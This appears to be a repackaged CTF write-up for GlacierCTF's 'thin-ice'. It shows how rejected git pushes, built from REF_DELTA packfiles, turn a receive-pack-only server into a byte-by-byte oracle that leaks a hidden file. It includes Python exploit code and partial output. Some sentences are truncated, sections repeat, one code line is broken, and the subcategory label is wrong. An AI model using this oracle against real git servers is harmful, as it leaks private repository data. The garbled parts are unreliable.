# thin-ice

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9B5701EC58910824`
> Repository: ygormendesx/Writeups-CTF2026
> Original path: GlacierCTF/MISC/thin-ice.md
> Source: https://github.com/ygormendesx/Writeups-CTF2026/blob/609209c88ca1ea9d714d3062e4ea802796e338b8/GlacierCTF/MISC/thin-ice.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** GlacierCTF
**Difficulty:** 

## Description

The challenge exposes a bare Git repository containing flag.txt, but conventional object retrieval is disabled. git-upload-pack and git-upload-archive are unavailable; only git-receive-pack is enabled, and an update hook refuses all reference updates. I found that I did not need a successful push to recover the flag. The receive-pack service resolves Git delta bases and reports individual reference-validation results. I used REF_DELTA objects to copy one unknown byte from an existing object and tested the 256 possible object IDs through reference updates, turning rejected pushes into a byte-extraction oracle. The recovery chain is:

## Concept

The challenge exposes a bare Git repository containing flag.txt, but conventional object retrieval is disabled. git-upload-pack and git-upload-archive are unavailable; only git-receive-pack is enabled, and an update hook refuses all reference updates. I found that I did not need a successful push to recover the flag. The receive-pack service resolves Git delta bases and reports individual reference-validation results. I used REF_DELTA objects to copy one unknown byte from an existing object and tested the 256 possible object IDs through reference updates, turning rejected pushes into a byte-extraction oracle. The recovery chain is:

## Objective

Reproduce the documented solution for thin-ice and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Repository configuration and attack surface
- Repository configuration and attack surface (command 2)
- Building a REF_DELTA oracle
- Building a REF_DELTA oracle (command 2)

## Tools

python, file, git

## Phases

### exploitation: Repository configuration and attack surface

I started with the provided startup script, which creates a repository containing a single tracked file. These were the relevant lines: The daemon starts with the following relevant service configuration: Since upload-pack is disabled, neither git clone nor git fetch could retrieve the objects. I could still obtain the current main reference from the receive-pack advertisement: The rejecting hook prevented reference updates, but I noticed that the server still unpacked objects and checked whethe

```bash
git init --quiet --initial-branch=main "$worktree"
printf '%s' "$(cat /flag.txt)" > "$worktree/flag.txt"
git -C "$worktree" add flag.txt
git -C "$worktree" commit --quiet -m 'test.'
git clone --quiet --bare "$worktree" /srv/git/shared.git
printf '#!/bin/sh\nexit 1\n' > /srv/git/shared.git/hooks/update
```

**Expected:** 2c7c30925427d63273b2fb14c7b81c6fe4197074 refs/heads/main

### exploitation: Repository configuration and attack surface (command 2)

I started with the provided startup script, which creates a repository containing a single tracked file. These were the relevant lines: The daemon starts with the following relevant service configuration: Since upload-pack is disabled, neither git clone nor git fetch could retrieve the objects. I could still obtain the current main reference from the receive-pack advertisement: The rejecting hook prevented reference updates, but I noticed that the server still unpacked objects and checked whethe

```bash
git daemon --export-all \
  --enable=receive-pack \
  --disable=upload-pack \
  --disable=upload-archive \
  --port=1337 /srv/git/shared.git
```

**Expected:** 2c7c30925427d63273b2fb14c7b81c6fe4197074 refs/heads/main

### analysis: Building a REF_DELTA oracle

A Git object is identified by a hash of its canonical representation: A REF_DELTA references an existing object by SHA-1 and describes how to build another object from it. I used a single-byte copy from a chosen offset of the remote base: For offsets below 256, 91 01 copies one byte from the existing object. I did not know the byte itself, but I could calculate the target SHA-1 for every possible candidate: I sent the actual byte-copy delta in the packfile and pointed each reference update at th

```python
import hashlib

def git_oid(kind, content):
    raw = kind.encode() + b" " + str(len(content)).encode() + b"\x00" + content
    return hashlib.sha1(raw).hexdigest()
```

**Expected:** candidate_target = known_prefix || candidate_byte || known_suffix
expected_oid     = SHA1(" \0" || candidate_target)
...
unpack ok
ng refs/heads/probe-correct hook declined
ng refs/heads/probe-wrong missing necessary objects

### analysis: Building a REF_DELTA oracle (command 2)

A Git object is identified by a hash of its canonical representation: A REF_DELTA references an existing object by SHA-1 and describes how to build another object from it. I used a single-byte copy from a chosen offset of the remote base: For offsets below 256, 91 01 copies one byte from the existing object. I did not know the byte itself, but I could calculate the target SHA-1 for every possible candidate: I sent the actual byte-copy delta in the packfile and pointed each reference update at th

```python
delta = (
    encode_varint(base_size)
    + encode_varint(target_size)
    + insert(known_prefix)
    + bytes([0x91, offset, 0x01])
    + insert(known_suffix)
)
```

**Expected:** candidate_target = known_prefix || candidate_byte || known_suffix
expected_oid     = SHA1(" \0" || candidate_target)
...
unpack ok
ng refs/heads/probe-correct hook declined
ng refs/heads/probe-wrong missing necessary objects

### analysis: Multiplexing candidate checks

At first, I tested each hexadecimal candidate with a separate push. This was expensive because the Git endpoint sometimes returned ERR access denied or repository not exported, even for an otherwise valid instance. I reduced the connection cost by sending many independent candidate-reference updates in one receive-pack request. The server returned a separate ng line for each reference. The tree SHA-1 appears in the commit as 40 ASCII hexadecimal characters, so each position had 16 candidates. I

**Expected:** One Git connection
    → one packfile containing 64 REF_DELTA candidates
    → 64 reference update commands
    → 64 individual status responses
    → four recovered hexadecimal characters
...
6fe60ef3d25dd3e8bccec929a4b44297e80e41a0

### exploitation: Recovering the blob object ID

A Git tree entry for the file has this binary layout: The known header is 16 bytes long, placing the unknown blob ID at tree offsets 16 through 35. Unlike the hexadecimal tree ID in the commit, each binary byte could be any value from 0x00 through 0xff. I therefore tested 256 candidates per byte, using the known tree object as the REF_DELTA base. I recovered the first binary byte, 5c, twice on separate challenge instances. I then used it as a positive control while testing two new positions per

**Expected:** 100644 flag.txt\0 || 20-byte binary blob SHA-1
...
5c5955cf03e044090e9db2f2280fe08acdb1c5e1

### recon: Discovering the blob length

Before copying bytes from the blob, the delta header must declare the exact base-object size. A REF_DELTA that declares the wrong base_size fails during unpacking. I checked this behavior locally: a 20-byte test blob accepted a delta declaring 20 bytes and rejected one declaring 21. My first remote probes tested sizes 40–67 without finding a match. I then included a known-size, 36-byte tree as a positive control for later tests. The size-recovery checkpoint gave: I later checked that length by h

**Expected:** BLOB_SIZE: 27

### flag_recovery: Extracting the flag with lightweight tag references

For the final extraction, I removed the need for helper commits and trees. The receive-pack service also validated refs/tags/... targets pointing directly to blob objects. Each batch contained: The packfiles were only about 336–344 bytes. I sent the candidate OIDs as reference-update commands instead of transmitting 768 separate objects. I recovered the flag bytes in nine batches: In Phase 28, I used 9 packfiles, 32 Git connections, and 6,930 checked reference responses to recover all 27 bytes.

**Expected:** 4 REF_DELTA objects:
    1 known-positive control
    3 one-byte copy probes

770 reference updates:
    1 positive control
    1 deliberately absent negative control
    3 × 256 candidate tag refs

### exploitation: Complete exploit

This Python script consolidates the final byte-extraction stage, after I had already recovered the commit ID, blob ID, and 27-byte blob size. It starts a challenge instance, solves PoW using my existing kCTF helper, checks the Git advertisement, runs nine three-byte batches, verifies the control responses, and checks the recovered blob SHA-1. The script uses the Python standard library and the kCTF PoW helper. For reproduction, save it as exploit.py, place kctf_pow.py alongside it, and run pytho

**Expected:** import hashlib
import os
import re
import socket
import struct
import subprocess
import time
import zlib
from urllib.parse import urlsplit

HOST = "challs.glacierctf.com"
HEAD = "2c7c30925427d63273b2fb14c7b81c6fe4197074"
BLOB = "5c5955cf03e044090e9db2f2280fe08acdb1c5e1"
SIZE = 27
SOLVER = "./kctf_pow.py"

def oid(kind, data):
    raw = kind.encode() + b" " + str(len(data)).encode() + b"\0" + data
    return hashlib.sha1(raw).hexdigest()

def varint(value):
    result = bytearray()
    while True:
        chunk = value & 127
        value >>= 7
        result.append(chunk | (128 if value else 0))
        if not value:
            return bytes(result)

def pack_header(kind, length):
    chunk = (kind >= 4
    result = bytearray()
    while length:
        result.append(chunk | 128)
        chunk = length & 127
        length >>= 7
    result.append(chunk)
    return bytes(result)

def insert(data):
    result = bytearray()
    for start in range(0, len(d
...
<REDACTED_FLAG>
...
Expected blob:      5c5955cf03e044090e9db2f2280fe08acdb1c5e1
Reconstructed blob: 5c5955cf03e044090e9db2f2280fe08acdb1c5e1
SHA1_MATCH: True

## Source

- Repository: `ygormendesx/Writeups-CTF2026`
- Path: `GlacierCTF/MISC/thin-ice.md`
- Commit: `609209c88ca1ea9d714d3062e4ea802796e338b8`
- URL: https://github.com/ygormendesx/Writeups-CTF2026/blob/609209c88ca1ea9d714d3062e4ea802796e338b8/GlacierCTF/MISC/thin-ice.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
